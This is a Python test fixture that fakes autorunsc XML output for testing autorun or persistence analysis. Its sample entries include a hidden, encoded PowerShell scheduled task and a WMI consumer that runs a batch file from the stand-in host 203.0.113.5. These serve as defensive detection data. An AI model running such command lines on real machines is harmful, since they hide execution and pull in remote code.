"""Synthetic ``autorunsc -x`` output for tests: UTF-16LE with a BOM, as Autorunsc writes it."""

from __future__ import annotations

from xml.sax.saxutils import escape


def xml_output(items: list[dict[str, str]], extra: str = "", root: str = "autoruns") -> bytes:
    body = "".join(
        "<item>" + "".join(f"<{tag}>{escape(value)}</{tag}>" for tag, value in item.items()) + "</item>\r\n"
        for item in items
    )
    text = f'<?xml version="1.0" encoding="utf-16"?>\r\n<{root}>\r\n{body}{extra}</{root}>\r\n'
    return b"\xff\xfe" + text.encode("utf-16-le")


def item(name: str, launch: str, image: str, company: str | None = "Contoso", **extra: str) -> dict[str, str]:
    fields = {
        "location": "HKLM\\SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Run",
        "itemname": name,
        "enabled": "Enabled",
        "profile": "System-wide",
        "launchstring": launch,
        "description": "desc",
        "version": "1.0",
        "imagepath": image,
        "time": "20260101-000000",
    }
    if company is not None:
        fields["company"] = company
    fields.update(extra)
    return fields


# The entries of tests/fixtures/autorunsc-ct-sample.tsv, by selector letter.
SAMPLE = {
    "l": [
        item("Updater", '"C:\\Users\\alice\\AppData\\Roaming\\upd\\upd.exe" -silent',
             "c:\\users\\alice\\appdata\\roaming\\upd\\upd.exe", company=None,
             location="HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run"),
        item("OldTool", "C:\\Program Files\\Old\\old.exe", "File not found: C:\\Program Files\\Old\\old.exe",
             company="Vendor Inc", enabled="Disabled"),
    ],
    "s": [
        item("WinDefend", "\"c:\\programdata\\microsoft\\windows defender\\platform\\4.18\\msmpeng.exe\"",
             "c:\\programdata\\microsoft\\windows defender\\platform\\4.18\\msmpeng.exe",
             company="Microsoft Corporation", location="HKLM\\System\\CurrentControlSet\\Services"),
        item("Spooler", "%SystemRoot%\\System32\\spoolsv.exe", "c:\\windows\\system32\\spoolsv.exe",
             company="Microsoft Corporation", location="HKLM\\System\\CurrentControlSet\\Services"),
    ],
    "t": [
        item("\\Maintenance\\Sync", "powershell.exe -nop -w hidden -enc SQBFAFgA",
             "c:\\windows\\system32\\windowspowershell\\v1.0\\powershell.exe", company=None,
             location="Task Scheduler"),
    ],
    "m": [
        item("ConsumerX", "cmd.exe /c \\\\203.0.113.5\\share\\x.bat", "", company=None, location="WMI"),
    ],
}


def sample_runner(calls: list[list[str]] | None = None):
    """A run_sysinternals_bytes stand-in returning SAMPLE per selector letter."""

    def run(name: str, args: list[str], timeout_seconds: int = 180, max_bytes: int = 0) -> bytes:
        if calls is not None:
            calls.append(args)
        return xml_output(SAMPLE.get(args[1], []))

    return run
